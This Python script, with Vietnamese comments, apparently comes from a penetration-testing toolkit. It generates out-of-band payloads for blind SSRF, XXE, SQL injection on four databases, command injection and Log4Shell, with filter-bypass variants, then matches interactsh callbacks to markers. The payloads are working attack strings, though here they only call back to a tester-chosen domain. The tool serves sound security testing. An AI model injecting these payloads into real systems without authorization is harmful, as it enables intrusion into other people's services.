#!/usr/bin/env python3
"""Điều phối tương tác ngoài băng OOB để đối chiếu các phép thử blind.

Dùng interactsh-client của ProjectDiscovery, đăng ký trong external_arsenal ở nhóm oob. Mỗi payload có hostname riêng chứa marker; callback DNS/HTTP/SMTP được ghép lại với điểm chèn. Các ví dụ nguồn gồm SSRF/XXE tạo DNS hoặc HTTP, SQLi tạo truy cập mạng, RCE gọi công cụ mạng và Log4Shell tạo DNS/LDAP. Callback chứng minh có tương tác tương ứng, chưa tự chứng minh mọi hậu quả như đọc dữ liệu nội bộ hoặc chạy lệnh.

Tạo payload và ghép callback có unit test không cần binary; listen()/poll() mới chạy interactsh-client.

Cách dùng:
  tools/oob_listener.py --payloads oob.example.com
  tools/oob_listener.py --payloads oob.example.com --class ssrf,sqli
  tools/oob_listener.py --listen
"""
from __future__ import annotations

import argparse
import json
import shutil
import subprocess
import sys
import uuid
from dataclasses import dataclass

VULN_CLASSES = ["ssrf", "xxe", "sqli", "rce", "log4shell"]


def _uid() -> str:
    return uuid.uuid4().hex[:12]


def oob_payloads(domain: str, classes: list[str] | None = None) -> dict[str, list[dict]]:
    """Trả dict nhóm lỗi → danh sách marker/payload. Mỗi payload có host <marker>.<domain> riêng để callback ghép đúng phép thử. Hàm không dùng mạng."""
    classes = classes or VULN_CLASSES
    out: dict[str, list[dict]] = {}

    if "ssrf" in classes:
        m = f"ssrf-{_uid()}.{domain}"
        out["ssrf"] = [
            {"marker": m, "payload": f"http://{m}/"},
            {"marker": m, "payload": f"https://{m}/"},
            # Các dạng thử bộ lọc nhưng vẫn có thể phân giải host của ta qua kênh ngoài.
            {"marker": m, "payload": f"http://{m}@127.0.0.1/"},
            {"marker": m, "payload": f"http://127.0.0.1#@{m}/"},
            {"marker": m, "payload": f"gopher://{m}:80/_GET / HTTP/1.0"},
        ]
    if "xxe" in classes:
        m = f"xxe-{_uid()}.{domain}"
        ext = (
            '<?xml version="1.0"?>'
            f'<!DOCTYPE r [<!ENTITY x SYSTEM "http://{m}/x">]>'
            "<r>&x;</r>"
        )
        # Mẫu XXE dùng parameter entity và evil.dtd ngoài để kiểm tra luồng đọc tài nguyên.
        param = (
            '<?xml version="1.0"?>'
            f'<!DOCTYPE r [<!ENTITY % p SYSTEM "http://{m}/evil.dtd"> %p;]>'
            "<r>1</r>"
        )
        out["xxe"] = [
            {"marker": m, "payload": ext},
            {"marker": m, "payload": param},
        ]
    if "sqli" in classes:
        m = f"sqli-{_uid()}.{domain}"
        out["sqli"] = [
            {"marker": m, "payload": f"'; exec master..xp_dirtree '\\\\{m}\\x'--"},  # Nhóm payload MSSQL.
            {"marker": m, "payload": f"' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\{m}\\\\x'))-- -"},  # Nhóm payload MySQL.
            {"marker": m, "payload": f"' || UTL_HTTP.REQUEST('http://{m}/')-- -"},  # Nhóm payload Oracle Database.
            {"marker": m, "payload": f"; COPY (SELECT '') TO PROGRAM 'nslookup {m}'-- -"},  # Nhóm payload PostgreSQL.
        ]
    if "rce" in classes:
        m = f"rce-{_uid()}.{domain}"
        out["rce"] = [
            {"marker": m, "payload": f"; curl http://{m}/"},
            {"marker": m, "payload": f"$(curl http://{m}/)"},
            {"marker": m, "payload": f"`nslookup {m}`"},
            {"marker": m, "payload": f"| ping -c1 {m}"},
            {"marker": m, "payload": f"&& powershell -c \"nslookup {m}\""},
        ]
    if "log4shell" in classes:
        m = f"log4j-{_uid()}.{domain}"
        out["log4shell"] = [
            {"marker": m, "payload": f"${{jndi:ldap://{m}/a}}"},
            {"marker": m, "payload": f"${{jndi:dns://{m}/a}}"},
            {"marker": m, "payload": f"${{${{lower:j}}ndi:ldap://{m}/a}}"},  # Biến thể thử vượt bộ lọc.
        ]
    return out


@dataclass
class Correlation:
    marker: str
    vuln_class: str
    protocol: str
    raw: dict


def correlate(interactions: list[dict], payloads: dict[str, list[dict]]) -> list[Correlation]:
    """Ghép tương tác interactsh với marker payload. Đầu ra -json có unique-id/full-id và protocol; so marker trong hostname đầy đủ. Hàm không gửi mạng."""
    # Lập chỉ mục marker tới nhóm lỗi.
    marker_class: dict[str, str] = {}
    for vclass, items in payloads.items():
        for it in items:
            marker_class[it["marker"]] = vclass

    results: list[Correlation] = []
    for inter in interactions:
        host = (
            inter.get("full-id")
            or inter.get("fullId")
            or inter.get("unique-id")
            or inter.get("host")
            or ""
        ).lower()
        proto = inter.get("protocol", inter.get("proto", "unknown"))
        for marker, vclass in marker_class.items():
            # Nhãn trái riêng như ssrf-abc123def456 còn được giữ trong host.
            left = marker.split(".")[0]
            if left and left in host:
                results.append(Correlation(marker, vclass, proto, inter))
                break
    return results


def _have_interactsh() -> bool:
    return shutil.which("interactsh-client") is not None


def listen(timeout: int | None = None) -> int:
    """Chạy interactsh-client ở chế độ JSON, truyền luồng tương tác ra stdout."""
    if not _have_interactsh():
        print("interactsh-client not found — install:\n"
              "  GOBIN=$HOME/go/bin go install "
              "github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest",
              file=sys.stderr)
        return 127
    cmd = ["interactsh-client", "-json"]
    try:
        return subprocess.call(cmd, timeout=timeout)
    except subprocess.TimeoutExpired:
        return 0
    except KeyboardInterrupt:
        return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="OOB interaction orchestrator (interactsh)")
    ap.add_argument("--payloads", metavar="OOB_DOMAIN",
                    help="generate blind-bug payloads for this interactsh domain")
    ap.add_argument("--class", dest="classes",
                    help=f"comma list of {','.join(VULN_CLASSES)}")
    ap.add_argument("--listen", action="store_true", help="run interactsh-client (-json)")
    ap.add_argument("--correlate", metavar="INTERACTIONS_JSON",
                    help="path to interactsh -json output; needs --payloads-file")
    ap.add_argument("--payloads-file", help="saved payloads JSON for --correlate")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args(argv)

    if args.listen:
        return listen()

    if args.correlate:
        inters = [json.loads(l) for l in open(args.correlate) if l.strip()]
        payloads = json.load(open(args.payloads_file)) if args.payloads_file else {}
        hits = correlate(inters, payloads)
        for h in hits:
            print(f"[CONFIRMED] blind {h.vuln_class} via {h.protocol} — marker {h.marker}")
        return 2 if hits else 0

    if args.payloads:
        classes = [c.strip() for c in args.classes.split(",")] if args.classes else None
        payloads = oob_payloads(args.payloads, classes)
        if args.json:
            print(json.dumps(payloads, indent=2))
        else:
            for vclass, items in payloads.items():
                print(f"# {vclass}")
                for it in items:
                    print(f"  {it['payload']}")
            print("\n# 1) run the listener:   tools/oob_listener.py --listen > inter.jsonl")
            print("# 2) inject the payloads above into the target")
            print("# 3) correlate hits:      tools/oob_listener.py --correlate inter.jsonl "
                  "--payloads-file payloads.json")
        return 0

    ap.error("provide --payloads <oob-domain>, --listen, or --correlate")


if __name__ == "__main__":
    sys.exit(main())
